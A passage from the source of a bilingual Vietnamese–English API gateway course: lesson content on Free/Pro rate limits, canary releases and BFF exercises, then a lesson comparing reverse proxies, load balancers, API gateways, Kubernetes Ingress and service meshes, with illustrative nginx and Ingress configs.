  <li><strong>[1–2 năm] "Công ty muốn mở API công khai gồm gói Free (60 req/phút) và Pro (600 req/phút), đồng thời thử bản v2 bằng canary 10%. Em thiết kế phần đó ở tầng gateway thế nào?"</strong>
    <br /><em>Trả lời mẫu:</em> Khai báo mỗi khách hàng là một Consumer có API key riêng thu hồi được và gắn cấu hình rate limit theo từng consumer (dùng Redis đếm chung khi chạy từ 2 node gateway trở lên), trả <code>429</code> kèm <code>Retry-After</code> và các header <code>RateLimit-*</code>. Với canary 10%, khai báo một upstream có hai target mang trọng số <code>90</code> (v1) và <code>10</code> (v2), theo dõi riêng tỉ lệ 5xx và p95 của v2 trên log/metric gateway, chạm ngưỡng lỗi thì kéo trọng số v2 về <code>0</code> ngay lập tức.
    <br /><em>Câu hỏi đào sâu "vì sao":</em> "Vì sao thu hồi một API key bị lộ ở gateway lại an toàn và nhanh hơn việc lưu danh sách key trong từng microservice?"
    <br /><em>Lỗi hay gặp:</em> Quên dùng kho đếm chung (Redis) khi có nhiều node gateway, hoặc bật canary mà không đặt ngưỡng quay lui rõ ràng.</li>
  <li><strong>[3+ năm · Senior / Platform] "Một nhóm vừa đẩy nhầm tệp <code>kong.yml</code> lên production làm toàn bộ route trả 404/500 suốt 5 phút. Em thiết kế lại quy trình thế nào để một lỗi cấu hình không bao giờ đánh sập cả hệ thống nữa?"</strong>
    <br /><em>Trả lời mẫu:</em> Coi cấu hình gateway nghiêm ngặt như mã nguồn production: lưu YAML khai báo trong Git, chạy kiểm tra cú pháp/schema và <code>deck diff</code> trong CI, bắt buộc review PR, triển khai lên staging trước rồi chạy bộ smoke-test kiểm mã trạng thái cốt lõi (200/401/429), phát hành dần có cơ chế tự quay lui khi 5xx tăng vọt, và khoá chặt Admin API để không ai sửa tay trực tiếp trên production.
    <br /><em>Câu hỏi đào sâu "vì sao":</em> "Chạy 3 node Kong phía sau Load Balancer giúp chống sập máy chủ, nhưng vì sao nó KHÔNG chống được lỗi đẩy nhầm tệp cấu hình?"
    <br /><em>Lỗi hay gặp:</em> Chỉ nói chuyện tăng số lượng server dự phòng mà bỏ qua phạm vi ảnh hưởng (blast radius) của cấu hình đẩy đồng loạt.</li>
</ol>

<h3>🧪 Thực hành (15–20 phút)</h3>
<div class="callout ok"><ol>
<li>Trước khi chạy lệnh, hãy đọc kỹ <code>chay/api-gateway-0-9-bat-dau-khi-nao-can/01-free-pro-and-canary.mjs</code> và tự viết ra giấy dự đoán mã HTTP của <code>FREE #3</code>, <code>FREE revoked</code> và số request rơi vào <code>quotes-v2</code> trong 20 lượt canary. Sau đó chạy <code>node chay/api-gateway-0-9-bat-dau-khi-nao-can/01-free-pro-and-canary.mjs</code> và đối chiếu từng dòng.</li>
<li>Mở <code>chay/api-gateway-0-9-bat-dau-khi-nao-can/01-free-pro-and-canary.mjs</code>, thêm gói thứ ba vào <code>CONSUMERS</code> (<code>key-team-01</code>, <code>id: &#39;team-lab&#39;</code>, <code>plan: &#39;team&#39;</code>, <code>limitPerMin: 10</code>, <code>active: true</code>), thêm dòng <code>await hit(&#39;TEAM #1&#39;, &#39;key-team-01&#39;);</code> đặt ngay trước mục 5 (mini dashboard), đổi <code>canaryPercent</code> ở bước 3 từ <code>10</code> thành <code>20</code>, chạy lại và xác nhận số request vào <code>quotes-v2</code> tăng từ 2 lên 4 trên 20 lượt, đồng thời dòng <code>consumer=team-lab</code> hiện ra trên mini dashboard.</li>
<li>Chạy <code>node chay/api-gateway-0-9-bat-dau-khi-nao-can/02-bff-vs-chatty-mobile.mjs</code>, quan sát mức giảm từ <code>556 bytes</code> xuống <code>117 bytes</code> và Cách 3 hạ cấp êm về <code>200</code>. Sau đó thêm trường <code>latestNotification: notif ? notif.latestTitle : null</code> vào <code>mobilePayload</code> trong <code>bffGateway</code>, chạy lại và kiểm tra các trường nội bộ như <code>internalAuditCode</code> và <code>dbReplicaHost</code> vẫn không bị lọt ra ngoài.</li>
<li>Tạo tệp <code>NOTES.md</code> trong thư mục dự án xuyên suốt của bạn và viết <strong>hai câu chốt đầu tiên</strong> cho Mục 0 (Câu 1: API Gateway giải bài toán gì và khi nào KHÔNG cần; Câu 2: lắp vội hoặc cấu hình sai thì hỏng gì).</li>
</ol>
<p><strong>Đạt khi:</strong> cả hai tệp Node chạy xong với mã thoát 0, bản sửa của <code>01-free-pro-and-canary.mjs</code> in ra <code>quotes-v2=4</code> ở mức canary 20% kèm dòng thống kê của <code>team-lab</code>, <code>02-bff-vs-chatty-mobile.mjs</code> trả thêm <code>latestNotification</code> mà không lộ trường nội bộ, và tệp <code>NOTES.md</code> đã lưu đủ hai câu tổng kết.</p></div>

<h3>🗂 Thuật ngữ trong bài</h3>
<div class="kv-grid">
  <div class="kv"><span class="k">Monolith (ứng dụng nguyên khối)</span><span class="v">Một tiến trình backend duy nhất chứa toàn bộ chức năng trong cùng một kho mã — thường chỉ cần Nginx thuần, chưa cần API Gateway riêng.</span></div>
  <div class="kv"><span class="k">Microservices (kiến trúc vi dịch vụ)</span><span class="v">Kiến trúc tách backend thành nhiều service triển khai độc lập (có thể khác ngôn ngữ như Node.js và Spring Boot).</span></div>
  <div class="kv"><span class="k">Backend-for-Frontend / BFF (backend riêng cho giao diện)</span><span class="v">Endpoint hoặc service mỏng thiết kế riêng cho một loại client (như điện thoại), gộp nhiều lời gọi nội bộ song song và lọc gọn JSON.</span></div>
  <div class="kv"><span class="k">Canary release (phát hành thử từng phần)</span><span class="v">Chuyển thử một tỉ lệ nhỏ lưu lượng thật (như 10%) sang phiên bản mới để kiểm chứng an toàn trước khi mở rộng toàn phần.</span></div>
  <div class="kv"><span class="k">Rollback (quay lui phiên bản)</span><span class="v">Đưa lưu lượng về lại phiên bản ổn định cũ ngay lập tức (kéo trọng số v2 về 0%) khi tỉ lệ lỗi hoặc độ trễ vượt ngưỡng.</span></div>
  <div class="kv"><span class="k">Tiered quota (hạn mức theo gói Free/Pro)</span><span class="v">Áp trần số request khác nhau cho từng gói khách hàng API và cưỡng chế đồng nhất tại cửa vào bằng mã <code>429</code>.</span></div>
  <div class="kv"><span class="k">Blast radius (phạm vi ảnh hưởng sự cố)</span><span class="v">Mức độ lan rộng khi một thành phần hoặc một cấu hình bị hỏng — rất lớn ở API Gateway vì toàn bộ lưu lượng đi qua đó.</span></div>
</div>

<h3>📌 Tóm tắt</h3>
<ul>
  <li>Đừng lắp API Gateway cho một monolith nhỏ (như cuongthai.com hiện vẫn giữ Nginx thuần cho một backend Express); chỉ dùng khi có nhiều service, nhiều loại client hoặc phải bán API có hạn mức theo gói.</li>
  <li>Suốt chín chương bạn sẽ tự tay dựng năm bài toán thực chiến: cổng JWT cho Node.js + Spring Boot, API Free/Pro có hạn mức, BFF điện thoại gộp 3 service, canary 10% quay lui ngay tại cổng, và dashboard độ trễ/5xx/429 từ log gateway.</li>
  <li>Hai demo Node chạy thật đã chứng minh chia gói Free/Pro, thu hồi khoá lộ, canary quay lui và cắt gọn dữ liệu BFF đều xử lý sạch ở cửa vào mà không làm rối code nghiệp vụ phía sau.</li>
  <li>Gateway giúp gom chính sách bảo mật về một chỗ nhưng tăng phạm vi ảnh hưởng khi sai cấu hình — vì vậy mọi cấu hình phải nằm trong Git, qua staging/smoke-test và khoá chặt Admin API.</li>
  <li>Giữ bốn thói quen học: đi đúng thứ tự chương, tự gõ lệnh và đoán output trước khi chạy, viết hai câu chốt sau mỗi chương, và nuôi một dự án xuyên suốt tới Dự án cuối 9.2.</li>
  <li>Học trước API Design, Nginx, Authentication và Docker; học kèm/sau với System Design, Redis, Observability và tiếp bước sang Kubernetes.</li>
</ul>

<a class="link-card" href="https://developer.konghq.com/gateway/" target="_blank" rel="noopener">
  <span class="lc-ico">🦍</span>
  <span class="lc-body"><span class="lc-title">Tài liệu chính thức Kong Gateway</span><span class="lc-sub">Tra cứu service, route, upstream, consumer và danh sách plugin của Kong (chú ý phân biệt bản OSS <code>kong:3.9</code> và plugin bản trả phí).</span></span>
</a>
<a class="link-card" href="https://developer.konghq.com/gateway/db-less-mode/" target="_blank" rel="noopener">
  <span class="lc-ico">📄</span>
  <span class="lc-body"><span class="lc-title">Kong DB-less &amp; Cấu hình khai báo</span><span class="lc-sub">Cách khai báo upstream có trọng số canary, consumer và plugin trong một tệp <code>kong.yml</code> quản lý bằng Git.</span></span>
</a>
<a class="link-card" href="https://microservices.io/patterns/apigateway.html" target="_blank" rel="noopener">
  <span class="lc-ico">🏛️</span>
  <span class="lc-body"><span class="lc-title">Microservices.io — Mẫu API Gateway &amp; BFF</span><span class="lc-sub">Phân tích lợi ích và đánh đổi của API Gateway và Backend-for-Frontend, gồm cả lúc nào không nên dùng.</span></span>
</a>
<a class="link-card" href="https://datatracker.ietf.org/doc/html/rfc6585" target="_blank" rel="noopener">
  <span class="lc-ico">📜</span>
  <span class="lc-body"><span class="lc-title">IETF RFC 6585 — Mã 429 Too Many Requests</span><span class="lc-sub">Tiêu chuẩn HTTP chính thức cho việc chặn quá hạn mức gói Free/Pro kèm header <code>Retry-After</code>.</span></span>
</a>
<a class="link-card" href="https://api-security.owasp.org/editions/2023/en/0x11-t10" target="_blank" rel="noopener">
  <span class="lc-ico">🛡️</span>
  <span class="lc-body"><span class="lc-title">OWASP API Security Top 10 (2023)</span><span class="lc-sub">10 rủi ro bảo mật API hàng đầu — như tiêu thụ tài nguyên không giới hạn và lỗi xác thực — được chặn ngay ở tầng gateway.</span></span>
</a>
<a class="link-card" href="https://engineering.fb.com/2021/10/05/networking-traffic/outage-details/" target="_blank" rel="noopener">
  <span class="lc-ico">🚨</span>
  <span class="lc-body"><span class="lc-title">Meta Engineering — Chi tiết sự cố ngày 04/10/2021</span><span class="lc-sub">Báo cáo kỹ thuật chính thức cho thấy một thay đổi cấu hình mạng thiếu rào kiểm có thể cắt đứt toàn bộ hệ thống phía sau.</span></span>
</a>
<p class="note-ct"><strong>Bài tiếp theo:</strong> <a href="/courses/api-gateway/learn?lessonSlug=api-gateway-0-1-so-sanh">0.1 — Gateway khác reverse proxy, load balancer, service mesh thế nào</a> — đặt cả bốn lên cùng một sơ đồ để không bao giờ nhầm khi thiết kế hay phỏng vấn.</p>
</div>
`,
    },
    {
      title: "0.1 — Gateway vs reverse proxy vs load balancer vs service mesh|||0.1 — Gateway khác reverse proxy, load balancer, service mesh thế nào",
      slug: "api-gateway-0-1-so-sanh",
      type: "LESSON",
      isFreePreview: true,
      description: "Đặt Reverse Proxy, Load Balancer, API Gateway, Kubernetes Ingress và Service Mesh lên cùng một bản đồ, chạy mô phỏng Node.js thật để thấy rõ giới hạn của Nginx thuần và khi nào cần tầng nào.",
      content: `
<div class="ml-en">
<span class="eyebrow">Section 0 · Lesson 0.1 · Comparing the four front-door &amp; mesh layers</span>
<h2>Reverse proxy, load balancer, API gateway and service mesh are four different jobs — put them on one map</h2>
<p class="lead">Every backend engineer eventually hears four overlapping terms thrown around in the same architecture review: <strong>reverse proxy</strong>, <strong>load balancer</strong>, <strong>API gateway</strong> and <strong>service mesh</strong>. Because all four accept network traffic and forward it onward, it is easy to blur them — or stack tools you do not need. In this lesson you will place all four onto a single request map, draw the exact line where plain Nginx stops being enough, see how Kubernetes Ingress and Gateway API fit into the picture, understand what Istio and Linkerd do inside the cluster, and run two real Node.js simulations that expose every boundary in live HTTP output.</p>

<h3>Four jobs on one map: North–South vs East–West</h3>
<p>In <a href="/courses/api-gateway/learn?lessonSlug=api-gateway-0-8-bat-dau-tai-day">Start here (1/2)</a> we pictured the backend as an office tower housing multiple companies. Zoom in on that tower now and you will notice there are actually <strong>four distinct roles</strong> guiding people and internal memos — each standing at a different doorway:</p>
<div class="kv-grid">
  <div class="kv"><span class="k">🚧 Gatehouse at the curb = Reverse Proxy</span><span class="v">Hides internal building addresses, terminates HTTPS/TLS, serves public brochures (static files), and splits visitors heading to the Web wing versus the API wing.</span></div>
  <div class="kv"><span class="k">🏢 Lobby reception desk = API Gateway</span><span class="v">Owns the API doorway (<strong>North–South traffic</strong> from outside clients into the system): checks each partner&#39;s badge (API key/JWT), enforces per-plan turnstile quotas, and routes to the right company (<code>rooms</code> vs <code>bookings</code>).</span></div>
  <div class="kv"><span class="k">🛗 Elevator dispatcher = Load Balancer</span><span class="v">Stands in front of <strong>identical copies of ONE service</strong> (for example <code>rooms-1</code> and <code>rooms-2</code>). Sends the next request to whichever healthy replica is ready and skips any replica that crashed.</span></div>
  <div class="kv"><span class="k">📻 Internal badge readers &amp; radios = Service Mesh</span><span class="v">Sits beside every office door <strong>inside the building</strong> (<strong>East–West traffic</strong> between services): encrypts calls with mutual TLS (mTLS), verifies which internal team is calling, and retries brief glitches automatically.</span></div>
</div>

<p>The single most useful mental split in modern backend architecture is traffic direction: <strong>North–South traffic</strong> crosses the outer perimeter between external clients (browsers, mobile apps, third-party partners) and your backend; <strong>East–West traffic</strong> travels sideways between internal services inside your own network (for instance, the Bookings service asking the Lab Rooms service whether <code>Lab-A101</code> is free). Reverse proxies, Ingress and API Gateways specialize in <strong>North–South</strong>; Service Meshes specialize in <strong>East–West</strong>; Load Balancers appear in both places whenever one service runs multiple replicas.</p>

<div class="callout ok"><p>↪ Already covered in <a href="/courses/nginx/learn?lessonSlug=nginx-3-1-proxy-pass">Nginx 3.1 (proxy_pass)</a> and <a href="/courses/nginx/learn?lessonSlug=nginx-9-1-khoi-upstream">Nginx 9.1 (upstream &amp; four balancing algorithms)</a>: how a reverse proxy rewrites paths with <code>proxy_pass</code> and distributes traffic across identical backends using round-robin, weights, <code>least_conn</code> and <code>ip_hash</code>. Also covered in <a href="/courses/networking-for-developers/learn?lessonSlug=netdev-10-1-l4-l7">Networking 10.1</a> and <a href="/courses/networking-for-developers/learn?lessonSlug=netdev-10-3-reverse-forward">Networking 10.3</a>: L4 vs L7 balancing and forward vs reverse proxies. We will not repeat those directives here — instead, we put all four layers on one map and focus on where each tool starts and stops.</p></div>

<div class="lz-stack">
  <div class="lz-layer"><span class="lz-k">1. Edge Reverse Proxy</span><span class="lz-v">Internet → TLS termination, hide internal IPs, route <code>/web/*</code> to frontend and <code>/api/*</code> to API Gateway. Knows HTTP, not API business consumers (e.g. Cloudflare, plain Nginx).</span></div>
  <div class="lz-layer"><span class="lz-k">2. API Gateway (North–South)</span><span class="lz-v">Verifies API key/JWT, enforces per-consumer rate limits, strips prefixes, caches public responses, routes across <strong>different services</strong> (<code>/api/rooms</code> vs <code>/api/bookings</code>) (e.g. Kong 3.9, AWS API Gateway, Apigee).</span></div>
  <div class="lz-layer"><span class="lz-k">3. Load Balancer (L4 / L7)</span><span class="lz-v">Spreads traffic across <strong>identical replicas of one service</strong> (<code>rooms-1</code>, <code>rooms-2</code>) and drops failed instances automatically (e.g. AWS NLB/ALB, HAProxy, Nginx <code>upstream</code>, Kong <code>upstream</code>).</span></div>
  <div class="lz-layer"><span class="lz-k">4. Service Mesh (East–West)</span><span class="lz-v">Proxies inside the cluster — traditionally a sidecar next to each pod (<code>bookings-sidecar</code> ↔ <code>rooms-sidecar</code>), or sidecarless in Istio ambient mode: automatic mTLS, SPIFFE identity policy, retries, timeouts and internal tracing (e.g. Istio, Linkerd).</span></div>
</div>

<table>
  <thead>
    <tr><th>Layer</th><th>Core question answered</th><th>Traffic direction</th><th>What it inspects</th><th>Typical tools</th></tr>
  </thead>
  <tbody>
    <tr><td><strong>Reverse Proxy</strong></td><td>How do I hide internal servers, terminate TLS and forward HTTP safely?</td><td>North–South (Client → Server)</td><td>Host, URL path, HTTP headers, client IP</td><td>Nginx, Caddy, Cloudflare proxy</td></tr>
    <tr><td><strong>Load Balancer</strong></td><td>Which healthy replica of <em>this same service</em> gets the next request?</td><td>Both (mostly front of replicas)</td><td>L4 (IP/TCP port) or L7 (HTTP path/cookies) + health checks</td><td>HAProxy, AWS ALB/NLB, Nginx <code>upstream</code>, Kong <code>upstream</code></td></tr>
    <tr><td><strong>API Gateway</strong></td><td>Who is this API consumer, what plan are they on, and which service owns this route?</td><td>North–South (External Client → Many Services)</td><td>API keys, JWT claims, consumer quotas, HTTP method/path/headers</td><td>Kong Gateway, AWS API Gateway, Apigee, Spring Cloud Gateway</td></tr>
    <tr><td><strong>Service Mesh</strong></td><td>How do internal services verify each other, encrypt calls and survive transient errors without duplicating library code?</td><td>East–West (Service A → Service B inside cluster)</td><td>Service identity (mTLS/SPIFFE), gRPC/HTTP status, retries, latency</td><td>Istio (Envoy), Linkerd (<code>linkerd2-proxy</code>)</td></tr>
  </tbody>
</table>

<p><strong>What if you mix up their roles?</strong> Suppose your project team routes every internal call from <code>bookings-service</code> to <code>rooms-service</code> back out through the public API Gateway ("hairpin routing"). Now internal calls waste external rate-limit quotas, add extra network hops, and break whenever public auth rules change. Conversely, suppose a team tries to use a Service Mesh alone as its public API front door: a mesh has no built-in concept of API consumers, per-partner API keys, or commercial Free/Pro quota plans. Each layer exists because the other three solve a different problem.</p>

<h3>How far can plain Nginx go — and where does an API Gateway take over?</h3>
<p>A common question from students who just finished the <a href="/courses/nginx">Nginx course</a> is: <em>"Nginx already has <code>proxy_pass</code>, <code>upstream</code> load balancing, TLS, gzip, and <code>limit_req</code>. Why would anyone ever install Kong?"</em> The honest answer is: <strong>plain Nginx takes you much farther than most blog posts admit — right up until you start managing API consumers as first-class objects.</strong></p>

<div class="note-ct"><p><strong>Real-world benchmark — cuongthai.com:</strong> cuongthai.com runs <code>Cloudflare (DNS + proxy) → nginx → Docker Compose</code> on a single 6 GB RAM VPS (Next.js frontend, Express + TypeScript backend, PostgreSQL via Prisma, Redis). Plain Nginx at the door handles TLS, static routing, and proxying to one Express backend effortlessly. Notice too how front-door errors behave in real life: on <strong>18/08/2026</strong>, building the backend with the wrong Dockerfile (Alpine/musl instead of glibc for Prisma) sent the container into a crash loop, so Nginx returned <strong>502 Bad Gateway for about seven minutes</strong>; and <strong>Cloudflare cuts requests running past ~100–125 seconds with HTTP 524</strong> (see <a href="/courses/networking-for-developers/learn?lessonSlug=netdev-10-4-ma-loi-gateway">Networking 10.4</a> on reading 502/503/504/524). None of those issues needed Kong — they were backend and timeout realities that happen behind any edge layer.</p></div>

<p>Look at how clean a plain Nginx configuration is when you only need path routing, simple upstream balancing and a flat per-IP limit <em>(illustrative snippet — not run on the authoring machine because Nginx is not installed here; note that <code>&#36;binary_remote_addr</code> uses the real TCP peer IP and cannot be spoofed with <code>X-Forwarded-For</code> — Demo 2 below shows both the shared-NAT problem of IP-only throttling and what goes wrong when a proxy is misconfigured to trust <code>X-Forwarded-For</code> from any client)</em>:</p>

<pre><code class="language-text"><span class="tok-comment"># nginx.conf — where plain Nginx shines (simple proxy + upstream LB + flat IP limit)</span>
<span class="tok-comment"># (illustrative only — not run on the authoring machine)</span>
events {}
http {
  limit_req_zone &#36;binary_remote_addr zone=ip_limit:10m rate=10r/m;

  upstream rooms_pool {
    server rooms-1:3001;
    server rooms-2:3002;
  }

  server {
    listen 80;
    location /web/ { proxy_pass http://web-frontend:3000; }
    location /api/rooms/ {
      limit_req zone=ip_limit burst=5 nodelay;
      proxy_pass http://rooms_pool/;
    }
  }
}</code></pre>

<p>That 20-line config is rock-solid for a single web app or a small internal tool. Now watch what happens when your LabFlow platform grows to serve external university departments, mobile apps and partner integrations, and your product manager asks for four routine API requirements:</p>
<ol>
  <li><strong>Per-consumer identity &amp; tiered plans:</strong> "Give <code>partner-free</code> 2 requests/minute and <code>partner-pro</code> 5 requests/minute, even when both students sit behind the exact same campus NAT IP." Plain Nginx <em>can</em> count by an arbitrary variable such as a header/key (<code>limit_req_zone &#36;http_apikey</code>) and split Free/Pro tiers using <code>map</code> blocks plus multiple zones — but you must manually list every key and tier inside <code>map</code>, write your own key validation/rejection rules, edit the config file and reload Nginx on every change, and live without a first-class <code>consumer</code> object.</li>
  <li><strong>JWT signature verification &amp; claim forwarding:</strong> "Verify RS256 JWT signatures once at the door, reject expired tokens, and forward verified identity downstream." Open-source plain Nginx has no native JWT verification directive (that belongs to commercial NGINX Plus or custom OpenResty/Lua code). Note a subtle detail with Kong&#39;s <code>jwt</code> plugin too: by default it does <strong>not</strong> check <code>exp</code> — you must explicitly set <code>config.claims_to_verify: [exp]</code> to reject expired tokens, and the plugin forwards Kong&#39;s <strong>consumer headers</strong> (such as <code>X-Consumer-ID</code> / <code>X-Consumer-Username</code>) downstream rather than automatically extracting an arbitrary user ID claim from the JWT payload.</li>
  <li><strong>Live consumer/key management without config reloads:</strong> "Revoke one leaked partner API key immediately via an API call without hand-editing text files and reloading Nginx." Be clear about Kong&#39;s two modes here: instant single-key revocation through the Admin API without editing files is only available when Kong runs with a <strong>database (PostgreSQL)</strong>. In <strong>DB-less mode</strong> (used in this course&#39;s local demos), the Admin API is read-only — revoking a key still means editing <code>kong.yml</code> and reloading the entire declarative file (via <code>POST /config</code> or <code>kong reload</code>).</li>
  <li><strong>Per-consumer observability:</strong> "Show me <code>429</code> counts and p95 latency broken down by API consumer and route." In Kong OSS, the <code>prometheus</code> plugin (with <code>status_code_metrics: true</code> and <code>per_consumer: true</code> — note that <code>status_code_metrics</code> defaults to <code>false</code> in Kong 3.x) labels status-code request counters by consumer so you can track <code>429</code> counts per partner directly from metrics, whereas latency histograms are <strong>not</strong> split by consumer (to avoid Prometheus cardinality explosion) — per-partner p95 latency must be computed from structured logs (<code>http-log</code> / <code>file-log</code>). Plain Nginx has no built-in consumer model, so even wiring those labels requires extra manual plumbing.</li>
</ol>
<p>That exact threshold is where an <strong>API Gateway</strong> like Kong takes over — and notice why Kong feels so familiar: <strong>Kong Gateway itself runs on top of OpenResty/Nginx</strong>, adding a declarative control model (Services, Routes, Upstreams, Consumers) and plug-and-play plugins so you do not write fragile Lua by hand. We will benchmark plain Nginx versus Kong side by side in <a href="/courses/api-gateway/learn?lessonSlug=api-gateway-7-1-kong-vs-nginx">Lesson 7.1</a>.</p>

<div class="pitfall co-tieu-de"><p><strong>Trap — thinking "Nginx is just a reverse proxy, so it cannot do load balancing, while Kong replaces Nginx completely."</strong> In reality, plain Nginx already performs both reverse proxying and L7 load balancing (<code>upstream</code>), and Kong is built <em>on top of</em> OpenResty/Nginx. The difference is not raw HTTP forwarding speed — it is whether you need API-level governance (consumers, keys/JWT, per-plan quotas, plugin chains) out of the box.</p></div>

<h3>Kubernetes Ingress and Gateway API: the cluster doorway</h3>
<p>When your team outgrows a single VPS with Docker Compose and moves to <strong>Kubernetes (K8s)</strong> — a container orchestrator that runs and restarts dozens of container instances (<strong>Pods</strong>) across multiple machines — you hit a new networking puzzle. Pod IP addresses are temporary: if a Pod crashes and Kubernetes replaces it, the new Pod gets a brand-new internal IP. Inside the cluster, a Kubernetes <strong>Service</strong> solves this by providing one stable virtual IP and basic L4 load balancing across matching Pods. But a Service alone is usually private inside the cluster — how does external HTTP/HTTPS traffic from the Internet enter?</p>
<p>That is the job of <strong>Kubernetes Ingress</strong>: a declarative YAML resource that defines HTTP/HTTPS routing rules (by hostname, URL path and TLS certificate) from outside the cluster into internal Services. One detail trips almost every beginner: <strong>creating an <code>Ingress</code> YAML object by itself does nothing</strong>. You must also install an <strong>Ingress Controller</strong> — an actual proxy program running inside the cluster (such as <strong>Kong Ingress Controller</strong> or F5&#39;s NGINX Ingress Controller) that watches Kubernetes for <code>Ingress</code> objects and automatically translates them into live proxy rules.</p>

<div class="callout warn"><p><strong>Important 2026 warning on NGINX Ingress Controllers:</strong> do <strong>not</strong> confuse the two separate projects with similar names. The community-maintained <code>kubernetes/ingress-nginx</code> project ceased maintenance in <strong>03/2026</strong>, so new clusters should not adopt it (prefer Kubernetes <strong>Gateway API</strong> or an actively maintained controller). By contrast, <strong>F5 NGINX Ingress Controller</strong> (<code>nginxinc/kubernetes-ingress</code>) is a separate codebase maintained independently by F5.</p></div>

<div class="lz-flow">
  <div class="lz-step"><span class="lz-k">Step 1</span><span class="lz-t">Cloud L4 Load Balancer</span><span class="lz-d">Gives the cluster one public IP and forwards TCP ports 80/443 to the cluster nodes.</span></div>
  <div class="lz-step"><span class="lz-k">Step 2</span><span class="lz-t">Ingress Controller</span><span class="lz-d">Reads <code>Ingress</code> or <code>Gateway API</code> YAML rules (e.g. Kong Ingress Controller or F5 NGINX Ingress Controller), terminates TLS and matches host/path.</span></div>
  <div class="lz-step"><span class="lz-k">Step 3</span><span class="lz-t">Kubernetes Service</span><span class="lz-d">Stable internal virtual endpoint (<code>rooms-svc</code>, <code>bookings-svc</code>) tracking healthy Pod IPs as containers scale or restart.</span></div>
  <div class="lz-step"><span class="lz-k">Step 4</span><span class="lz-t">Application Pods</span><span class="lz-d">Individual Node.js or Spring Boot replicas (<code>rooms-1</code>, <code>rooms-2</code>) executing business logic.</span></div>
</div>

<p>Here is what a standard Kubernetes <code>Ingress</code> manifest looks like <em>(illustrative YAML — not run on the authoring machine because there is no Kubernetes cluster here)</em>:</p>

<pre><code class="language-yaml"><span class="tok-comment"># ingress.yaml — standard Kubernetes Ingress (basic host/path routing only)</span>
<span class="tok-comment"># (illustrative only — not run on the authoring machine; requires a K8s cluster)</span>
apiVersion: networking.k8s.io/v1
kind: Ingress
metadata:
  name: labflow-ingress
  annotations:
    <span class="tok-comment"># Extra policies like rate limiting are NOT standard in Ingress;</span>
    <span class="tok-comment"># every controller invents its own vendor-specific annotations!</span>
    konghq.com/strip-path: "true"
spec:
  ingressClassName: kong
  rules:
    - host: api.labflow.local
      http:
        paths:
          - path: /api/rooms
            pathType: Prefix
            backend:
              service:
                name: rooms-svc
                port:
                  number: 3001
          - path: /api/bookings
            pathType: Prefix
            backend:
              service:
                name: bookings-svc
                port:
                  number: 8080</code></pre>

<p>Notice the comment inside <code>annotations:</code> — that is the core limitation of classic Ingress. The standard <code>Ingress</code> spec only covers basic host, path and TLS routing. As soon as teams wanted header-based routing, weighted canary splits, or API auth, every Ingress Controller invented incompatible custom annotations. To fix that, Kubernetes created the <strong>Gateway API</strong> (introducing structured resources like <code>GatewayClass</code>, <code>Gateway</code> and <code>HTTPRoute</code> that separate infrastructure operators from app developers and natively support weighted traffic splitting and header matching). Still, full API management — consumer registries, API key lifecycle, per-plan quotas — lives at the <strong>API Gateway</strong> layer (for example, running Kong as your Ingress or Gateway API controller). Both Ingress and Gateway API will be covered in depth in <a href="/courses/kubernetes/learn?lessonSlug=k8s-3-3-ingress">Kubernetes 3.3 (Ingress &amp; TLS)</a> and <a href="/courses/kubernetes/learn?lessonSlug=k8s-3-4-gateway">Kubernetes 3.4 (Gateway API)</a>.</p>

<h3>Istio and Linkerd inside the cluster: what a Service Mesh really does</h3>
<p>Now step past the front door into the interior of a large microservice system. Suppose you have 25 services written in Node.js, Spring Boot, Python and Go. Whenever <code>bookings-service</code> calls <code>rooms-service</code> internally (<strong>East–West traffic</strong>), five reliability and security headaches appear:</p>
<ul>
  <li><strong>Encryption &amp; identity inside the network:</strong> How does <code>rooms-service</code> prove that the caller really is <code>bookings-service</code> and not a compromised pod scanning the private subnet?</li>
  <li><strong>Short-lived TLS certificate rotation:</strong> Rotating mTLS certificates manually across 25 services in 4 languages is a nightmare.</li>
  <li><strong>Consistent retries and timeouts:</strong> If a Node.js developer writes an aggressive retry loop while a Java developer forgets timeouts, one hiccup triggers a cascading outage.</li>
  <li><strong>Uniform East–West telemetry:</strong> You want latency, error rate and traces for every internal hop without forcing every team to upgrade the same SDK.</li>
</ul>
<p>A <strong>Service Mesh</strong> — most commonly <strong>Istio</strong> or <strong>Linkerd</strong> — solves this by pulling network plumbing out of application code and into dedicated data-plane proxies. Traditionally this uses a tiny <strong>sidecar proxy</strong> (Envoy in Istio, <code>linkerd2-proxy</code> in Linkerd) injected right beside every Pod: your Node.js or Spring Boot code still makes a plain local HTTP call, while the sidecar transparently upgrades the connection to mTLS, attaches a cryptographic workload identity (such as a SPIFFE ID), retries transient <code>503</code> errors, and emits telemetry. Note that a service mesh is <strong>no longer sidecar-only</strong>: Istio also provides a sidecarless <strong>ambient mode</strong> (stable since <strong>Istio 1.24</strong>), which splits data-plane work into a per-node L4 proxy (<strong><code>ztunnel</code></strong> for mTLS and identity) plus optional L7 <strong><code>waypoint</code> proxies</strong> only where HTTP routing or L7 policies are needed.</p>

<div class="lz-map">
  <div class="lz-node"><span class="lz-badge">1</span><div class="lz-nbody"><div class="lz-ntitle">Control Plane (Istiod / Linkerd control plane)</div><div class="lz-nsub">Does NOT handle user data packets directly. Acts as the certificate authority and policy brain: issues short-lived mTLS certs and pushes routing/authz rules to every sidecar.</div></div></div>
  <div class="lz-node"><span class="lz-badge">2</span><div class="lz-nbody"><div class="lz-ntitle">Outbound Sidecar next to bookings-service (Data Plane)</div><div class="lz-nsub">Intercepts outgoing call from <code>bookings</code>, wraps it in mTLS with <code>bookings</code>&#39;s identity, applies timeout and retry policy on transient 503s.</div></div></div>
  <div class="lz-node"><span class="lz-badge">3</span><div class="lz-nbody"><div class="lz-ntitle">Inbound Sidecar next to rooms-service (Data Plane)</div><div class="lz-nsub">Verifies the caller&#39;s mTLS certificate against authorization rules (rejects rogue pods with <code>403</code>), records metrics, and hands the clean request to <code>rooms-service</code>.</div></div></div>
</div>

